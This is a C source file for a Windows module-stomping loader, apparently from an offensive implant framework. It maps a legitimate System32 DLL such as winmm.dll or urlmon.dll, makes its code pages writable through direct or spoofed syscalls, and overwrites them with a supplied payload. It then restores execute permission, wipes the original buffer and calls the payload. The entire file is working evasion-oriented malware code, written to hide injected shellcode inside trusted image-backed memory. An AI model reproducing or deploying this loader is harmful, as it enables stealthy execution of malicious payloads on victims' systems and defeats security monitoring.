
#include "stomp.h"

#include <winternl.h>

#ifdef vba
#include "apt/vba.h"
#endif

#include "apt/spoof.h"

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) (((LONG)(s)) >= 0)
#endif
#ifndef OBJ_CASE_INSENSITIVE
#define OBJ_CASE_INSENSITIVE 0x00000040
#endif
#ifndef FILE_SYNCHRONOUS_IO_NONALERT
#define FILE_SYNCHRONOUS_IO_NONALERT 0x00000020
#endif
#ifndef FILE_NON_DIRECTORY_FILE
#define FILE_NON_DIRECTORY_FILE 0x00000040
#endif
#ifndef SEC_IMAGE
#define SEC_IMAGE 0x01000000
#endif
#ifndef SECTION_ALL_ACCESS
#define SECTION_ALL_ACCESS 0x000F001F
#endif
#ifndef ViewUnmap
#define ViewUnmap 2
#endif
#ifndef IMAGE_NT_SIGNATURE
#define IMAGE_NT_SIGNATURE 0x00004550
#endif

#ifdef dbg_on
static void st_dbg_line(const char* tag, const WCHAR* name,
                        unsigned int v1, unsigned int v2) {
    static const char hx[] = "0123456789abcdef";
    char buf[192];
    int i = 0;
    int j;
    while (*tag && i < 120)
        buf[i++] = *tag++;
    for (j = 0; j < 24 && name && name[j] && i < 150; j++)
        buf[i++] = (char)name[j];
    if (v1 || v2) {
        buf[i++] = ' ';
        buf[i++] = '0';
        buf[i++] = 'x';
        for (j = 28; j >= 0; j -= 4)
            buf[i++] = hx[(v1 >> j) & 0xF];
        buf[i++] = ' ';
        buf[i++] = '0';
        buf[i++] = 'x';
        for (j = 28; j >= 0; j -= 4)
            buf[i++] = hx[(v2 >> j) & 0xF];
    }
    buf[i] = 0;
    ss_dbg(buf);
}
#define STDBG(t) ss_dbg(t)
#define STDBGV(t, n, a, b) st_dbg_line(t, n, (unsigned int)(a), (unsigned int)(b))
#else
#define STDBG(t) ((void)0)
#define STDBGV(t, n, a, b) ((void)0)
#endif

static int st_wcslen(const WCHAR* s) {
    int n = 0;
    while (s[n])
        n++;
    return n;
}

static unsigned int st_le32(const unsigned char* p) {
    return (unsigned int)p[0] | ((unsigned int)p[1] << 8) |
           ((unsigned int)p[2] << 16) | ((unsigned int)p[3] << 24);
}

static int st_image_size(HANDLE file, unsigned int* out) {
    unsigned char hdr[0x1000];
    IO_STATUS_BLOCK iosb;
    unsigned int elf;
    LONG st;
    if (!ssn_NtReadFile)
        return 0;
    if (ss_spoof_available())
        st = spoofed(NtReadFile, file, 0, 0, 0, &iosb, hdr,
                        (unsigned long)sizeof(hdr), 0, 0, 0);
    else
        st = sl_NtReadFile(file, 0, 0, 0, &iosb, hdr,
                           (unsigned long)sizeof(hdr), 0, 0, 0);
    if (!NT_SUCCESS(st))
        return 0;
    if (hdr[0] != 'M' || hdr[1] != 'Z')
        return 0;
    elf = st_le32(hdr + 0x3C);
    if (elf + 24 + 60 > (unsigned int)sizeof(hdr))
        return 0;
    if (st_le32(hdr + elf) != IMAGE_NT_SIGNATURE)
        return 0;
    *out = st_le32(hdr + elf + 24 + 56);
    return *out ? 1 : 0;
}

int ss_map_image_backed(ctx_t* ctx, const WCHAR* path, const WCHAR* dbgname,
                        size_t min_extra,
                        void** out_base, unsigned long long* out_size) {
    UNICODE_STRING un;
    OBJECT_ATTRIBUTES oa;
    IO_STATUS_BLOCK iosb;
    HANDLE file = 0;
    HANDLE sec = 0;
    void* base = 0;
    unsigned long long view = 0;
    unsigned int imgsz = 0;
    LONG st;

    *out_base = 0;
    *out_size = 0;
    un.Length = (USHORT)(st_wcslen(path) * (int)sizeof(WCHAR));
    un.MaximumLength = (USHORT)(un.Length + (int)sizeof(WCHAR));
    un.Buffer = (PWSTR)path;
    oa.Length = (ULONG)sizeof(oa);
    oa.RootDirectory = 0;
    oa.ObjectName = &un;
    oa.Attributes = OBJ_CASE_INSENSITIVE;
    oa.SecurityDescriptor = 0;
    oa.SecurityQualityOfService = 0;

    if (ss_spoof_available())
        st = spoofed(NtCreateFile, &file, GENERIC_READ | 0x00100000UL ,
                        &oa, &iosb, 0,
                        FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, FILE_OPEN,
                        FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT, 0, 0);
    else
        st = sl_NtCreateFile(&file, GENERIC_READ | 0x00100000UL ,
                             &oa, &iosb, 0,
                             FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, FILE_OPEN,
                             FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT, 0, 0);
    if (!NT_SUCCESS(st) || !file) {
        STDBGV("map_openf:", dbgname, (unsigned int)st, 0);
        return 0;
    }
    if (st_image_size(file, &imgsz)) {

        STDBGV("map_sz:", dbgname, imgsz, 0);
        if ((unsigned long long)imgsz < (unsigned long long)min_extra) {
            if (ctx->NtClose && file)
                ctx->NtClose(file);
            return 0;
        }
        if (ss_spoof_available())
            st = spoofed(NtCreateSection, &sec, SECTION_ALL_ACCESS, 0, 0,
                            PAGE_READONLY, SEC_IMAGE, file);
        else
            st = sl_NtCreateSection(&sec, SECTION_ALL_ACCESS, 0, 0,
                                    PAGE_READONLY, SEC_IMAGE, file);
        if (!NT_SUCCESS(st))
            STDBGV("map_secf:", dbgname, (unsigned int)st, 0);
    } else {
        STDBGV("map_hdrf:", dbgname, 0, 0);
        st = (LONG)0xC000000AL;
    }
    if (NT_SUCCESS(st)) {

        if (ss_spoof_available())
            st = spoofed(NtMapViewOfSection, sec, (HANDLE)-1, &base, 0, 0, 0,
                            &view, (unsigned long*)(uintptr_t)ViewUnmap, 0,
                            PAGE_READONLY);
        else
            st = sl_NtMapViewOfSection(sec, (HANDLE)-1, &base, 0, 0, 0, &view,
                                       (unsigned long*)(uintptr_t)ViewUnmap, 0,
                                       PAGE_READONLY);
        if (!NT_SUCCESS(st))
            STDBGV("map_mapf:", dbgname, (unsigned int)st, 0);
    }

    if (ctx->NtClose) {
        if (sec)
            ctx->NtClose(sec);
        if (file)
            ctx->NtClose(file);
    }
    if (!NT_SUCCESS(st) || !base || !view)
        return 0;
    *out_size = view;
    *out_base = base;
    return 1;
}

#ifdef stomp

#define stomp_off 0x1000u

static const WCHAR* const stomp_cands[] = {
    L"wintypes.dll", L"powrprof.dll", L"mscms.dll", L"winmm.dll",
    L"urlmon.dll", L"msftedit.dll", L"windowscodecs.dll", L"shell32.dll"
};

#ifdef stomp_dll

#define stomp_override stomp_dll
#endif

int ss_stomp_run(ctx_t* ctx, const unsigned char* payload, size_t len) {
    WCHAR dir[260];
    WCHAR full[320];
    const WCHAR* order[9];
    unsigned int ci;
    unsigned int li;
    unsigned int total = 0;
    unsigned int n;

    if (!payload || !len || !ctx)
        return 1;
    if (!ssn_NtCreateFile || !ssn_NtReadFile || !ssn_NtCreateSection ||
        !ssn_NtMapViewOfSection || !ssn_NtProtectVirtualMemory) {
        STDBG("stomp_nosn");
        return 1;
    }
    if (!ss_system32(ctx, dir, (int)(sizeof(dir) / sizeof(dir[0])))) {
        STDBG("stomp_nodir");
        return 1;
    }
    STDBGV("stomp_dir:", dir, 0, 0);
#ifdef stomp_dll
    order[total++] = stomp_override;
#endif
    for (li = 0; li < (unsigned int)(sizeof(stomp_cands) / sizeof(stomp_cands[0])); li++)
        order[total++] = stomp_cands[li];
    for (ci = 0; ci < total; ci++) {
        const WCHAR* cand = order[ci];
        void* img = 0;
        unsigned long long view = 0;
        unsigned long long sz;
        void* p;
        unsigned long old = 0;
        LONG st;

        n = 0;
        full[n++] = L'\\';
        full[n++] = L'?';
        full[n++] = L'?';
        full[n++] = L'\\';
        {
            int i = 0;
            while (dir[i] && n < 300)
                full[n++] = dir[i++];
            i = 0;
            while (cand[i] && n < 318)
                full[n++] = cand[i++];
        }
        full[n] = 0;

        if (!ss_map_image_backed(ctx, full, cand,
                                 (size_t)(stomp_off + len), &img, &view))
            continue;

        if (view < (unsigned long long)stomp_off + (unsigned long long)len) {
            STDBGV("stomp_tiny:", cand, view, (unsigned int)len);
            continue;
        }

        p = (unsigned char*)img + stomp_off;
        sz = (len + 0xFFF) & ~(size_t)0xFFF;
        if (ss_spoof_available())
            st = spoofed(NtProtectVirtualMemory, (HANDLE)-1, &p, &sz, PAGE_READWRITE, &old);
        else
            st = sl_NtProtectVirtualMemory((HANDLE)-1, &p, &sz, PAGE_READWRITE, &old);
        if (NT_SUCCESS(st)) {
            unsigned char* d = (unsigned char*)img + stomp_off;
            size_t k = len;
            const unsigned char* s = payload;
            while (k--)
                *d++ = *s++;
            p = (unsigned char*)img + stomp_off;
            sz = (len + 0xFFF) & ~(size_t)0xFFF;
            if (ss_spoof_available())
                st = spoofed(NtProtectVirtualMemory, (HANDLE)-1, &p, &sz, PAGE_EXECUTE_READ, &old);
            else
                st = sl_NtProtectVirtualMemory((HANDLE)-1, &p, &sz, PAGE_EXECUTE_READ, &old);
        }
        if (!NT_SUCCESS(st)) {
            STDBGV("stomp_protf:", cand, (unsigned int)st, 0);
            continue;
        }

        STDBGV("stomp_ok:", cand, view, (unsigned int)len);

        ss_scrub_free(ctx, (void*)payload, len);
#ifdef vba

        ss_vba_init(ctx, (unsigned char*)img + stomp_off, (unsigned long long)len);
#endif

        ((void (*)(void))(uintptr_t)((unsigned char*)img + stomp_off))();
        return 2;
    }
    STDBG("stomp_none");
    return 1;
}

#endif
